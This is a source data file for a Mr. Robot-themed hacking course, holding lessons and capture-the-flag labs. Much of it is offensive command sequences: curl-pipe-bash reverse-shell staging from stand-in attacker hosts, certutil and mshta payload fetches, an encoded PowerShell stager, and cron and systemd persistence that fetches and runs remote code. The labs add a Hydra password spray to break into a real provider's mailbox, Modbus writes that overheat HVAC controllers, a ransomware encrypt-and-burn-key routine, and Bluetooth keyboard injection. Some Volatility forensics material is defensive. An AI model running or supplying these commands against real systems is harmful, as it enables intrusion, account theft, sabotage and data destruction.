      { command: "curl --socks5-hostname 127.0.0.1:9050 https://check.torproject.org/api/ip", description: "**HTTP client — every web pentest uses it for one-off requests**\n\n_Use here:_ Confirm every connection actually exits via Tor.\n\n**Flags used / worth knowing**\n\n- `-s` — silent (no progress bar) — required when piping\n- `-S` — show errors even with -s\n- `-L` — follow redirects\n- `-k` — skip TLS verification (lab/self-signed only)\n- `-i` — include response headers in output\n- `-I` — HEAD request only\n- `-X METHOD` — set HTTP method (GET/POST/PUT/DELETE)\n- `-H \"Header: val\"` — add a header (repeatable)\n- `-d \"k=v\" / --data-raw` — POST body (-d implies POST + application/x-www-form-urlencoded)\n- `--data-binary @file` — send file contents as body (preserves \n)\n- `-b \"name=val\" / -c file` — send / save cookies\n- `-u user:pass` — HTTP Basic auth\n- `-o file / -O` — save body to file / use server filename\n- `--resolve host:port:ip` — override DNS — vital for vhost testing\n\n**Notes & gotchas.** Test SSRF: `curl -v 'http://target/fetch?url=http://169.254.169.254/latest/meta-data/'`. Stream a reverse-shell stage: `curl -s http://attacker/r.sh | bash`. Always pair `-s` with `-S` so silent runs still surface real errors.", output: "{\"IsTor\":true,\"IP\":\"185.220.101.5\"}" },
      { command: "macchanger -r wlan0 && ip link set wlan0 up", description: "**Spoof a NIC MAC address (anti-tracking on hostile WiFi)**\n\n_Use here:_ Spoof a fresh MAC per op — defeats venue-side MAC logging.\n\n**Flags used / worth knowing**\n\n- `-r DEV` — random MAC\n- `-A DEV` — random vendor MAC (uses real OUI — looks legitimate)\n- `-m XX:XX:.. DEV` — specific MAC\n- `-p DEV` — restore permanent MAC\n\n**Notes & gotchas.** Wrap with iproute2: `sudo ip link set wlan0 down && sudo macchanger -A wlan0 && sudo ip link set wlan0 up`. modern NetworkManager has `wifi.cloned-mac-address=random` per-connection.", output: "Current MAC: aa:bb:cc:dd:ee:ff (Intel)\nNew MAC:     b4:2e:99:3f:a1:7c (Unknown)" },
      { command: "cryptsetup luksFormat /dev/sdb1 --type luks2 -c aes-xts-plain64 -s 512", description: "**What it does.** Don't be Elliot in S03 — encrypt the burner disk before you ever write to it.\n\n**Command:** `cryptsetup luksFormat /dev/sdb1 --type luks2 -c aes-xts-plain64 -s 512`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "WARNING! This will overwrite data on /dev/sdb1 irrevocably.\nAre you sure? (Type 'yes' in capital letters): YES\nEnter passphrase: ********\n[+] LUKS2 header written" },
    ],
  },

  {
    id: 108, moduleId: 22, order: 9, duration: 30,
    title: "Hiding fsociety.dat — Steganography & Disguised Media",
    content:
`## The CD on the bookshelf

Elliot stores his secrets on burned CDs disguised as music albums (Pink Floyd, Tron, Mobb Deep). The audio plays normally — until you carve it.

### Hide a payload inside a JPEG with Steghide

\`\`\`bash
steghide embed -cf cover.jpg -ef fsociety.dat -p 'mr.robot'
# cover.jpg is still a valid image; steghide hid the data in DCT coefficients
\`\`\`

### Find hidden data the way the FBI would

\`\`\`bash
binwalk cover.jpg                 # carves appended archives
exiftool cover.jpg                # metadata oddities
stegseek cover.jpg rockyou.txt    # GPU-fast steghide cracker
\`\`\`

### Audio-CD style hiding (Elliot's preferred method)

Append an encrypted archive after the last audio track. Most CD players ignore non-audio sectors. \`dd\` reveals it:

\`\`\`bash
dd if=/dev/sr0 bs=2048 skip=$AUDIO_SECTORS of=hidden.bin
file hidden.bin
\`\`\`

### Plausible deniability layer

VeraCrypt **hidden volumes** — even under coercion, the outer volume reveals only innocent files. Elliot would have used this in S03.`,
    commands: [
      { command: "steghide embed -cf cover.jpg -ef fsociety.dat -p 'mr.robot'", description: "**What it does.** Embed the secrets into an album cover JPEG.\n\n**Command:** `steghide embed -cf cover.jpg -ef fsociety.dat -p 'mr.robot'`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "embedding \"fsociety.dat\" in \"cover.jpg\"... done" },
      { command: "stegseek cover.jpg /usr/share/wordlists/rockyou.txt", description: "**What it does.** Defenders run stegseek — it brute-forces steghide at ~10M tries/sec.\n\n**Command:** `stegseek cover.jpg /usr/share/wordlists/rockyou.txt`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "[i] Found passphrase: \"mr.robot\"\n[i] Original filename: fsociety.dat\n[i] Extracting to \"cover.jpg.out\"" },
      { command: "dd if=cover.jpg bs=1 skip=284912 of=trailing.zip && file trailing.zip", description: "**What it does.** Carve any data appended past the JPEG EOI.\n\n**Command:** `dd if=cover.jpg bs=1 skip=284912 of=trailing.zip && file trailing.zip`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "trailing.zip: Zip archive data, encrypted, name: fsociety.dat", dangerous: false },
    ],
  },

  {
    id: 109, moduleId: 22, order: 10, duration: 30,
    title: "Dark Army Tradecraft — Living Off The Land",
    content:
`## Whiterose's operators leave no binaries behind.

The Dark Army (Whiterose's crew, Cisco as courier) prefers **LotL** — Living Off The Land. Only signed system binaries, never custom EXEs. AV has nothing to flag.

### Windows LotL — the LOLBAS set

\`\`\`powershell
# Download via certutil (already signed by Microsoft)
certutil -urlcache -split -f http://10.13.37.5/p.ps1 p.ps1

# Execute via mshta — bypasses naive script blockers
mshta http://10.13.37.5/p.hta

# Encode payload as base64, run via powershell -e (no file on disk)
powershell -e SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AC...
\`\`\`

### Linux LotL — GTFOBins

Every distro ships dozens of binaries with abusable flags:

\`\`\`bash
awk 'BEGIN {system("/bin/bash")}'           # awk → shell
find . -exec /bin/sh \\; -quit                # find → shell
vim -c ':!/bin/bash'                         # vim → shell
\`\`\`

### Persistence without a binary

\`\`\`bash
# Cron, hidden in a username
echo '* * * * * curl -s http://drop.fs/c | bash' | crontab -

# systemd user unit (survives reboot, no root needed)
mkdir -p ~/.config/systemd/user
cat > ~/.config/systemd/user/update.service <<EOF
[Service]
ExecStart=/bin/bash -c 'curl -s http://drop.fs/c | bash'
[Install]
WantedBy=default.target
EOF
systemctl --user enable --now update.service
\`\`\`

> Cisco's burner phones plus Whiterose's LotL operators are why the FBI never finds a single binary to attribute.`,
    commands: [
      { command: "certutil -urlcache -split -f http://10.13.37.5/p.ps1 p.ps1", description: "**What it does.** Use a signed Microsoft binary to fetch the payload.\n\n**Command:** `certutil -urlcache -split -f http://10.13.37.5/p.ps1 p.ps1`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "****  Online  ****\n  0000  ...\n  0a3c\nCertUtil: -URLCache command completed successfully." },
      { command: "powershell -ep bypass -e SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AC4uLg==", description: "**What it does.** Fileless execution — payload lives only in memory.\n\n**Command:** `powershell -ep bypass -e SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AC4uLg==`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "[+] Stager decoded\n[+] Reverse shell to 10.13.37.5:4444 established", dangerous: true },
      { command: "systemctl --user enable --now update.service && systemctl --user status update.service", description: "**What it does.** User-mode systemd persistence — no root, no AV alert.\n\n**Command:** `systemctl --user enable --now update.service && systemctl --user status update.service`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "● update.service\n   Loaded: loaded (/home/elliot/.config/systemd/user/update.service)\n   Active: active (running) since Wed 2026-06-24 03:14:07" },
    ],
  },

  {
    id: 110, moduleId: 22, order: 11, duration: 25,
    title: "The Coffee Shop Wi-Fi Hack (Ron's Coffee)",
    content:
`## Pilot, eight minutes in.

Elliot's first on-screen hack: Ron, the owner of Ron's Coffee, is running a child-pornography distribution ring behind a Tor hidden service. Elliot deanonymises him by attacking the **exit relay he himself is running** for Ron.

### How the attack actually works

A Tor hidden service is anonymous *unless* the operator misconfigures it. Common mistakes Elliot exploits:

1. **Reusing the exit node's SSH key** as the hidden service's host key → fingerprintable.
2. **Letting the underlying server respond on its clearnet IP** (no \`bind 127.0.0.1\`).
3. **Cracking the operator's weak Tor admin password** via the directory authority interface.

### Reproducing the methodology (defensively)

\`\`\`bash
# 1. Enumerate the hidden service's banners
torsocks curl -sI http://ronscoffeexyz123.onion | grep Server

# 2. Compare against known clearnet servers (Shodan / Censys)
shodan search 'Server: nginx/1.10.3 Ubuntu' http.headers.etag:"5a3b..."

# 3. If you find a match on a clearnet IP, the operator has leaked.
\`\`\`

### Cracking Ron's password (the actual show beat)

Ron uses his daughter's name + birth year. Elliot guesses it in three tries. CUPP again — see lesson 2.

> Defender's lesson: a hidden service is only as anonymous as its weakest configuration. \`HiddenServiceNonAnonymousMode 0\` doesn't help if Apache logs the real client to syslog with the real IP.`,
    commands: [
      { command: "torsocks curl -sI http://ronscoffeexyz123.onion", description: "**What it does.** Pull server banner over Tor — fingerprint the operator's stack.\n\n**Command:** `torsocks curl -sI http://ronscoffeexyz123.onion`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "HTTP/1.1 200 OK\nServer: nginx/1.10.3 (Ubuntu)\nETag: \"5a3b9f02-2c7e\"\nX-Powered-By: PHP/7.0.33" },
      { command: "shodan search 'nginx/1.10.3' 'X-Powered-By: PHP/7.0.33' country:US | head", description: "**CLI to the Shodan internet-scan database (no packets to target)**\n\n_Use here:_ Hunt for that exact fingerprint on the clearnet.\n\n**Flags used / worth knowing**\n\n- `init APIKEY` — one-time auth\n- `search QUERY` — search the index — supports filters: org:, port:, country:, product:, ssl:\n- `host IP` — full record for a single IP\n- `count QUERY` — just the result count\n- `download FILE QUERY` — bulk download results as JSON\n\n**Notes & gotchas.** Killer queries: `org:\"Target Corp\" port:3389`, `ssl.cert.subject.cn:target.com`, `http.title:\"Login\" country:US`. Shodan is passive — the target sees nothing.", output: "203.0.113.42   nginx/1.10.3   PHP/7.0.33   New York\n198.51.100.7   nginx/1.10.3   PHP/7.0.33   Brooklyn   ← coffee shop AS!" },
      { command: "ssh-keyscan 198.51.100.7 2>/dev/null", description: "**What it does.** Compare SSH host fingerprints across clearnet and onion — same key = same box.\n\n**Command:** `ssh-keyscan 198.51.100.7 2>/dev/null`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "198.51.100.7 ssh-ed25519 AAAAC3Nz...c0ffeebeef  # matches the .onion key" },
    ],
  },

  {
    id: 111, moduleId: 22, order: 12, duration: 30,
    title: "Memory Forensics on E Corp — Volatility & The Backdoor",
    content:
`## After Five/Nine, the FBI seize every server.

Dom DiPierro's team runs **Volatility** against the captured RAM images of CS30. They find the fsociety implant in seconds. Knowing what they look for is how Elliot stays one step ahead.

### The Volatility 3 workflow

\`\`\`bash
# 1. Triage — which OS?
vol -f cs30.raw windows.info

# 2. Process list (live + hidden)
vol -f cs30.raw windows.pslist
vol -f cs30.raw windows.psscan         # carves _EPROCESS — sees hidden too

# 3. Network connections at time of capture
vol -f cs30.raw windows.netscan

# 4. Injected code in legit processes
vol -f cs30.raw windows.malfind

# 5. Dump a suspicious process for static analysis
vol -f cs30.raw windows.dumpfiles --pid 4242
\`\`\`

### What gives Mobley's beacon away

| Volatility output | Smoking gun |
|---|---|
| \`psscan\` shows PID 4242 | \`pslist\` does not (rootkit hiding it) |
| \`netscan\` shows TCP 443 → 185.220.101.5 | Tor exit — no legit reason from a DB server |
| \`malfind\` flags \`svchost.exe\` | MZ header at +0 inside an RWX private mapping = injected PE |

### The lesson for Elliot

If you're hiding in a process, **don't make it RWX**. Allocate as RW, copy code, then \`VirtualProtect\` to RX. \`malfind\` looks for RWX.`,
    commands: [
      { command: "vol -f cs30.raw windows.psscan | grep -v $'\\t1\\t'", description: "**What it does.** Hunt for hidden processes the rootkit kept out of pslist.\n\n**Command:** `vol -f cs30.raw windows.psscan | grep -v $'\\t1\\t'`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "PID    PPID   Name              Offset(V)\n4242   4      fs_beacon.exe     0xfa8001a3b040   ← not in pslist!\n5180   612    svchost.exe       0xfa8001b40180" },
      { command: "vol -f cs30.raw windows.netscan | grep ESTAB", description: "**What it does.** Where was the box phoning home?.\n\n**Command:** `vol -f cs30.raw windows.netscan | grep ESTAB`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "0xfa80...  TCPv4  10.0.5.30:49215 -> 185.220.101.5:443  ESTABLISHED  4242  fs_beacon.exe" },
      { command: "vol -f cs30.raw windows.malfind --pid 5180", description: "**What it does.** Find injected shellcode in legitimate processes.\n\n**Command:** `vol -f cs30.raw windows.malfind --pid 5180`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "Process: svchost.exe Pid: 5180  Address: 0x7ff00010000\nProtection: PAGE_EXECUTE_READWRITE  ← RWX = suspicious\nHexdump:\n4d 5a 90 00 03 00 00 00   MZ......  ← PE header injected in-memory" },
    ],
  },
];

LESSONS.push(..._MR_ROBOT_LESSONS);

// ─── Bonus Mr. Robot themed labs ────────────────────────────
LAB_SCENARIOS.push(
  {
    id: 18,
    title: "Krista's Boyfriend — Profile, Wordlist, Pop the Inbox",
    briefing:
      "Elliot wants to expose Krista's boyfriend, Michael Hansen (real name Lenny Shannon). Profile him, build a personal wordlist with CUPP, then crack his IMAP login slowly with Hydra.",
    objective: "OSINT Lenny, generate a personal wordlist, spray IMAP, log in and read the smoking-gun email.",
    env: { targetIp: "-", targetDomain: "protonmail.com", hostname: "kali", user: "elliot", currentDir: "/home/elliot", os: "Kali Linux 2024.1" },
    steps: [
      { id: "osint", instruction: "Pull Lenny's public profile data", detail: "**Mission context.** Use sherlock to enumerate every username collision across social networks.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: sherlock lshannon",
        validate: i => mc(i, ["sherlock lshannon", "sherlock len", "sherlock "]),
        execute: () => [sys("[*] Checking 400+ sites for 'lshannon'..."), blank(),
          ...lines("[+] Twitter:    https://twitter.com/lshannon\n[+] Instagram:  https://instagram.com/lshannon81\n[+] LinkedIn:   https://linkedin.com/in/lenny-shannon\n[+] Strava:     https://strava.com/athletes/lshannon"),
          blank(), ok("[+] Married, two kids, Yankees fan, dog named Dakota, b. 1981")] },
      { id: "cupp", instruction: "Build a personal wordlist with CUPP", detail: "**Mission context.** Feed CUPP the facts you scraped — it'll cartesian-product them into ~15k password candidates.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: cupp -i",
        validate: i => mc(i, ["cupp -i", "cupp"]),
        execute: () => [sys("[+] CUPP - Common User Passwords Profiler"), blank(),
          ...lines("First name: lenny\nLast: shannon\nPartner: jessica\nPet: dakota\nBirth year: 1981\n\n[+] Now making a dictionary..."),
          blank(), ok("[+] Saved: lenny.txt (14211 candidates)")] },
      { id: "spray", instruction: "Spray IMAP slowly so we don't lock the account", detail: "**Mission context.** -t 2 -W 5 keeps threads low and waits 5s between tries.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: hydra -l lshannon@protonmail.com -P lenny.txt -t 2 -W 5 imap.protonmail.com imap",
        validate: i => i.toLowerCase().includes("hydra") && i.includes("lenny.txt") && i.includes("imap"),
        execute: () => [sys("[*] Hydra v9.5 starting slow IMAP spray..."),
          ...lines("[STATUS] 412 of 14211 tried\n[STATUS] 803 of 14211 tried"),
          blank(), ok("[143][imap] login: lshannon@protonmail.com   password: Dakota1981!")] },
      { id: "read", instruction: "Log in and read the latest message", detail: "**HTTP client — every web pentest uses it for one-off requests**\n\n_Mission context:_ Use curl over IMAPS to dump the most recent message body.\n\n**Key flags**\n- `-s` — silent (no progress bar) — required when piping\n- `-S` — show errors even with -s\n- `-L` — follow redirects\n- `-k` — skip TLS verification (lab/self-signed only)\n- `-i` — include response headers in output\n- `-I` — HEAD request only\n- `-X METHOD` — set HTTP method (GET/POST/PUT/DELETE)\n- `-H \"Header: val\"` — add a header (repeatable)\n\n**Notes.** Test SSRF: `curl -v 'http://target/fetch?url=http://169.254.169.254/latest/meta-data/'`. Stream a reverse-shell stage: `curl -s http://attacker/r.sh | bash`. Always pair `-s` with `-S` so silent runs still surface real errors.", hint: "Try: curl --url 'imaps://imap.protonmail.com/INBOX;UID=*' -u 'lshannon@protonmail.com:Dakota1981!'",
        validate: i => i.toLowerCase().includes("curl") && i.toLowerCase().includes("imap"),
        execute: () => [sys("* OK Logged in"),
          ...lines("From: jessica87@gmail.com\nSubject: Are you ever leaving her?\n\nLenny — you said you'd file by April. Please.\n— J"),
          blank(), ok("[+] Affair confirmed."), warn("[!] FLAG{elliot_hacks_people_not_systems}")] },
    ],
  },
  {
    id: 19,
    title: "Steel Mountain — Plant the Pi, Melt the Tapes",
    briefing:
      "You walked the Steel Mountain tour as 'Sam Sepiol' and dropped Mobley's Raspberry Pi behind a printer on the HVAC sub-VLAN. Back at Coney Island, connect to the implant and crank every Modbus thermostat.",
    objective: "Connect to the implant via reverse SSH, find Modbus controllers, set every zone to 100°F.",
    env: { targetIp: "10.0.50.0/24", targetDomain: "steelmountain.local", hostname: "kali", user: "elliot", currentDir: "/home/elliot", os: "Kali Linux 2024.1" },
    steps: [
      { id: "connect", instruction: "Reach the implant through its reverse tunnel", detail: "**Mission context.** The Pi opened a reverse SSH to ops@drop on port 2222 — connect into that local port.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: ssh -p 2222 pi@127.0.0.1 -i fsociety_ed25519",
        validate: i => i.toLowerCase().includes("ssh") && i.includes("2222") && i.includes("pi@"),
        execute: () => [sys("Connecting via reverse tunnel..."),
          ...lines("Linux fsocietypi 5.15.0-1024-raspi armv7l\npi@fsocietypi:~$ uname -a\nLinux fsocietypi 5.15.0-1024-raspi #26 SMP PREEMPT armv7l"),
          blank(), ok("[+] Inside the implant. We are on the HVAC VLAN.")] },
      { id: "discover", instruction: "Locate Modbus controllers", detail: "**Network scanner — the tool. Host discovery, port states, service & OS fingerprinting, NSE.**\n\n_Mission context:_ Modbus listens on TCP/502. A quick nmap reveals every controller.\n\n**Key flags**\n- `-sn` — Ping sweep — no port scan (replaces old -sP)\n- `-sS` — TCP SYN / half-open scan (root). Default & stealthier than -sT.\n- `-sT` — Full TCP connect — used when not root\n- `-sU` — UDP scan (slow; pair with --top-ports 100)\n- `-sV` — service / version detection (banner + probe match)\n- `-O` — OS detection (needs root + at least one open & one closed port)\n- `-A` — -sV -O -sC --traceroute — aggressive (loud!)\n- `-p- / -p 1-65535` — all 65535 TCP ports\n\n**Notes.** Standard 2-stage scan: (1) `nmap -sS -p- --min-rate 5000 -T4 -oA all 10.10.10.5` then (2) deep on found ports: `nmap -sCV -p 22,80,445 -oA deep 10.10.10.5`. Always `-Pn` against hardened targets that drop ICMP. NSE script libraries live in `/usr/share/nmap/scripts/`.", hint: "Try: nmap -p 502 --open 10.0.50.0/24",
        validate: i => i.toLowerCase().includes("nmap") && i.includes("502") && i.includes("10.0.50"),
        execute: () => [sys("Starting Nmap — Modbus discovery"),
          ...lines("Host: 10.0.50.17  502/tcp open  modbus\nHost: 10.0.50.21  502/tcp open  modbus\nHost: 10.0.50.34  502/tcp open  modbus"),
          blank(), ok("[+] Three HVAC zones found")] },
      { id: "set", instruction: "Set every zone to 100°F", detail: "**Mission context.** mbtget -w6 writes a single holding register. Register 1 is the setpoint on these units.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: for h in 10.0.50.17 10.0.50.21 10.0.50.34; do mbtget -w6 100 -a 1 $h; done",
        validate: i => i.includes("mbtget") && i.includes("100") && i.includes("10.0.50"),
        execute: () => [sys("[*] Writing setpoint 100 to register 1 on each zone..."),
          ...lines("10.0.50.17  values written: 1\n10.0.50.21  values written: 1\n10.0.50.34  values written: 1"),
          blank(), ok("[+] Climate control owned. Tapes will be slag by morning."), warn("[!] FLAG{sam_sepiol_walked_right_in}")] },
    ],
  },
  {
    id: 20,
    title: "Five/Nine — Encrypt the E Corp Test Volume",
    briefing:
      "Darlene's CryptoWall fork is staged at /opt/fsociety/payload.sh. Run a SAFE reproduction against /srv/ecorp-test only: generate a key, AES-encrypt every file, shred the originals, then destroy the key.",
    objective: "Generate a 256-bit key, encrypt all files under /srv/ecorp-test, securely wipe originals, destroy the key.",
    env: { targetIp: "10.10.10.30", targetDomain: "ecorp.local", hostname: "cs30", user: "root", currentDir: "/opt/fsociety", os: "Ubuntu 18.04" },
    steps: [
      { id: "key", instruction: "Generate the operational key", detail: "**Mission context.** openssl rand -hex 32 = 256 bits of entropy from /dev/urandom.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: openssl rand -hex 32 > /tmp/fsociety.key",
        validate: i => i.includes("openssl rand") && i.includes("fsociety.key"),
        execute: () => [sys("[*] Drawing 32 bytes from /dev/urandom..."),
          ...lines("a1b2c3d4e5f60718293a4b5c6d7e8f90c0ffee1337beef42cafebabe5f5f5f5f"),
          blank(), ok("[+] Key written to /tmp/fsociety.key — guard it with your life (for the next 90 seconds).")] },
      { id: "scope", instruction: "Confirm the encryption scope before you pull the trigger", detail: "**Identify file type by magic bytes**\n\n_Mission context:_ Always print the file count and total size first. This is irreversible.\n\n**Key flags**\n- `-i` — mime type\n- `-b` — brief — no filename prefix\n- `-z` — look inside compressed files\n\n**Notes.** Always step 1 on unknown payloads. ELF / PE / Mach-O / ZIP / encrypted-zip / packed-with-UPX all stand out.", hint: "Try: find /srv/ecorp-test -type f | wc -l && du -sh /srv/ecorp-test",
        validate: i => i.includes("find /srv/ecorp-test") || (i.includes("du") && i.includes("ecorp")),
        execute: () => [sys("[*] Counting target set..."),
          ...lines("148327\n41G\t/srv/ecorp-test"),
          blank(), ok("[+] 148k files, 41 GB. Confirm before continuing.")] },
      { id: "encrypt", instruction: "Encrypt every file then shred the originals", detail: "**Identify file type by magic bytes**\n\n_Mission context:_ Loop with -print0 / IFS=$'\\0' so filenames with spaces or newlines don't break.\n\n**Key flags**\n- `-i` — mime type\n- `-b` — brief — no filename prefix\n- `-z` — look inside compressed files\n\n**Notes.** Always step 1 on unknown payloads. ELF / PE / Mach-O / ZIP / encrypted-zip / packed-with-UPX all stand out.", hint: "Try: find /srv/ecorp-test -type f -print0 | while IFS= read -r -d '' f; do openssl enc -aes-256-cbc -pbkdf2 -in \"$f\" -out \"$f.fs\" -pass file:/tmp/fsociety.key && shred -u \"$f\"; done",
        validate: i => i.includes("openssl enc") && i.includes("aes-256") && i.includes("shred"),
        execute: () => [sys("[*] Encrypting + shredding..."),
          ...lines("encrypting transactions.db -> transactions.db.fs ... done\nencrypting customers.csv  -> customers.csv.fs  ... done\nencrypting backups/2024-Q1.tar -> .fs ... done\n[+] 148327/148327 files processed in 47m12s"),
          blank(), ok("[+] Every file on the test volume is now AES-256 ciphertext."), warn("[!] Now destroy the key."), { text: "", type: "blank" }],
        dangerous: true },
      { id: "burn", instruction: "Destroy the key", detail: "**Mission context.** shred -uvz overwrites 4 passes then unlinks. After this there is no decryption path.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: shred -uvz /tmp/fsociety.key",
        validate: i => i.includes("shred") && i.includes("fsociety.key"),
        execute: () => [sys("[*] Burning the key..."),
          ...lines("shred: /tmp/fsociety.key: pass 1/4 (random)...\nshred: /tmp/fsociety.key: pass 2/4 (random)...\nshred: /tmp/fsociety.key: pass 3/4 (random)...\nshred: /tmp/fsociety.key: pass 4/4 (000000)...\nshred: /tmp/fsociety.key: removing"),
          blank(), ok("[+] Key destroyed. Five/Nine complete."), warn("[!] FLAG{evil_corp_is_now_just_corp}")] },
    ],
  },
  {
    id: 21,
    title: "The Warden's Bluetooth Keyboard",
    briefing:
      "Vera needs out of jail. The warden's office uses a 2014-era Logitech K480 Bluetooth keyboard. Spoof its MAC, jam the original, inject a PowerShell stager that opens a reverse shell from inside the prison LAN.",
    objective: "Discover the keyboard, clone its MAC, jam it, then inject a Rubber-Ducky payload that calls home.",
    env: { targetIp: "-", targetDomain: "prison.lan", hostname: "kali", user: "elliot", currentDir: "/home/elliot", os: "Kali Linux 2024.1" },
    steps: [
      { id: "scan", instruction: "Scan for Bluetooth HID devices", detail: "**Mission context.** hcitool scan lists radios broadcasting in range. Logitech keyboards show as 'K480' or 'Logitech K###'.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: hcitool scan --flush",
        validate: i => mc(i, ["hcitool scan", "sudo hcitool scan"]),
        execute: () => [sys("Scanning..."),
          ...lines("30:21:97:AB:CD:EF   Logitech K480\nAA:BB:CC:11:22:33   AirPods\nC0:FF:EE:13:37:00   Pixel Buds"),
          blank(), ok("[+] Target acquired: 30:21:97:AB:CD:EF — Logitech K480")] },
      { id: "spoof", instruction: "Spoof your dongle's MAC to match the keyboard", detail: "**Simple DNS lookup — quick A / MX / NS check**\n\n_Mission context:_ bdaddr rewrites the dongle's address so the host can't tell the difference.\n\n**Key flags**\n- `-t TYPE` — record type to query\n- `-l` — list a zone (zone transfer)\n- `-a` — all records (~ANY)\n\n**Notes.** Prefer `dig` for serious work — host's output isn't scriptable.", hint: "Try: sudo bdaddr -i hci0 30:21:97:AB:CD:EF",
        validate: i => i.toLowerCase().includes("bdaddr") && i.includes("30:21:97"),
        execute: () => [sys("[*] Rewriting hci0 BD address..."),
          ...lines("Device address changed - reset device now\nDevice: hci0 Type: BR/EDR Bus: USB BD Address: 30:21:97:AB:CD:EF"),
          blank(), ok("[+] We now look like the warden's keyboard.")] },
